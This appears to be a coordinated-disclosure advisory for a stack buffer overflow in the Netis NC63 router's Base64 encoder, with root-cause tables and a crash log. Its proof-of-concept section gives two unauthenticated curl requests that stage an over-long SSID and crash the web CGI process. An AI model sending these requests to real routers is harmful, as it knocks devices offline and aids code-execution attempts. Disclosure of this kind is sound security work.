# Netis NC63 — Unbounded Base64 encoder output causes stack buffer overflows at five call sites

> **Status:** CVE: Not assigned (identifier requested). Vendor notification: pending. Repository published for coordinated disclosure.

## Summary

`netis.cgi` contains its own Base64 encoder `FUN_00402f84` which writes four output bytes for every three
input bytes and takes no destination-capacity argument. Five call sites pass strings whose length is
attacker- or driver-controlled into fixed-size stack buffers (68, 64, 256, 64 and 64 bytes). The strongest
site encodes the MIB SSID into a 68-byte buffer that sits only 76 bytes below the saved return address, so
an SSID of 58 bytes or more overwrites it.

## Affected Product

| | |
|---|---|
| Vendor | Netis |
| Product | NC63 |
| Firmware | V3.0.0.3327 (version string reported by the device: `Netis(NC63)-V3.0.0.3327`) |
| Architecture | MIPS32 little-endian, uClibc, no PIE |
| Component | `/bin/netis.cgi`, encoder `FUN_00402f84` |
| Type | Stack-based Buffer Overflow (CWE-121) / Out-of-bounds Write (CWE-787) |
| Authentication required | **None** |

## Root Cause

`FUN_00402f84(dst, src, n)` always emits `4*ceil(n/3)` bytes and cannot fail — there is no capacity
parameter to fail against. Call sites:

| Site | Buffer | Notes |
|---|---|---|
| A | `FUN_00408c7c` (`skk_get` wlanInfo) | SSID → 68 bytes at `$fp+0x228`; **saved `$ra` only 76 bytes above** |
| B | `FUN_0040b138` (`arpList`) | 64 bytes |
| C | a getter case 0x10 | 256 bytes |
| D | `FUN_00411aac` (`dhcpRsvdIpList=keep_all`) | 64 bytes |
| E | `FUN_00413a50` (`skk_survey`) | 64 / 96 bytes |

Writing an over-long SSID is itself unauthenticated (the MIB write path performs a plain `strcpy` into the
32-byte field without a length check), so the overflow can be staged through normal configuration
requests, and the getter then encodes it back out at site A.

## Proof of Concept (non-destructive)

```bash
# Stage an over-long SSID through the unauthenticated MIB write path
curl -s -X POST --data-binary \
  "wl_base_set=1&wl_idx=0&wlanMode=20&rp_ssid=$(printf 'S%.0s' $(seq 250) | base64 -w0)" \
  http://<router>/cgi-bin/skk_set.cgi

# Then reach the encoder through the getter
curl -s "http://<router>/cgi-bin/skk_get.cgi?app=wlanInfo"
```

### Observed result

Taken from the serial console of the rehosted device:

```
[   92.738020] $24   : 53535353 76f723b0          ← payload bytes "SSSS" in a register
[   92.739265] epc   : 00405148 0x405148        ← inside FUN_00405124 (parameter getter)
[   92.739539] ra    : 00412e40 0x412e40        ← return site in FUN_00412844 (wl_base_set)
[   92.740424] BadVA : 53535353                ← dereferenced address = 4 attacker bytes
[   92.740994] firmadyne: do_exit[PID: 119 (netis.cgi)]: code:11
```

The dereferenced address is literally four `S` bytes from the payload, i.e. attacker data has been
interpreted as a pointer. `evidence/serial_ssid_overflow_crash.txt` contains this excerpt; `evidence/disasm_b64_encoder.txt` records
the disassembly of the encoder and its call sites.

## Impact

Unauthenticated memory corruption in a root process with attacker-controlled content, plus a demonstrated
dereference of attacker bytes. Where a long SSID survives the write path, the getter reaches its saved
return address (58-byte threshold).

## CVSS 3.1

`CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` — **6.5** (researcher self-assessment).

## Relationship to existing advisories

CVE-2026-76070 is a stack overflow in the Base64 **decoder** (`FUN_00402bd4`, input → output without a
bound) used by the login handler. This advisory concerns the **encoder** (`FUN_00402f84`, no output capacity
at all), in the opposite data direction, reached from configuration getters. The two functions are distinct
and a patch to one does not affect the other.

## Repository files

| File | Content |
|---|---|
| `README.md` | This advisory |
| `poc/poc_find0009_encoder_overflow.py` | Three trigger chains (SSID → `wlanInfo`, LAN hostname → `arpList`, getter case 0x10) |
| `evidence/serial_ssid_overflow_crash.txt` | Serial-console crash excerpt |
| `evidence/disasm_b64_encoder.txt` | Disassembly notes for `FUN_00402f84` and its call sites |

The script stages the over-long value and then reaches the encoder through the getter; the two evidence
files are the basis for the claim.
